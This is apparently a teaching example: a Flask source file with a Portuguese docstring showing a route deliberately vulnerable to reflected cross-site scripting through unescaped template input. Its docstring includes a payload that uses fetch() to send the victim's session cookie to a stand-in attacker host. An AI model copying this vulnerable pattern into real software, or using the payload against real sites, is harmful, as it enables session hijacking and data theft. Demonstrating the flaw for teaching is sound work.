"""
VULNERÁVEL — Cross-Site Scripting (XSS Refletido)

Esta rota Flask pega um parâmetro de busca (`q`) da URL e o insere
diretamente no HTML de resposta, sem escapar. Como o conteúdo do
usuário vira HTML/JS interpretado pelo navegador, um atacante pode
injetar um payload como:

    /search?q=<script>alert(document.cookie)</script>

...ou, mais realisticamente, um payload que rouba o cookie de sessão
da vítima e envia para um servidor do atacante:

    /search?q=<script>fetch('https://atacante.com/roubo?c='+document.cookie)</script>

Se a vítima clicar num link malicioso contendo esse `q`, o script do
atacante roda no contexto (origin) do site vulnerável — podendo
sequestrar a sessão da vítima, roubar dados, ou modificar a página.

Note que `render_template_string` com um template montado via
f-string desliga o autoescape do Jinja2, que normalmente protegeria
contra isso.
"""

from flask import Flask, request, render_template_string

app = Flask(__name__)


@app.route("/search")
def search():
    q = request.args.get("q", "")

    # !!! VULNERÁVEL: a entrada do usuário vira HTML sem nenhum escape !!!
    template = f"""
    <html>
      <body>
        <h1>Resultados para: {q}</h1>
      </body>
    </html>
    """
    return render_template_string(template)


if __name__ == "__main__":
    app.run(debug=True)
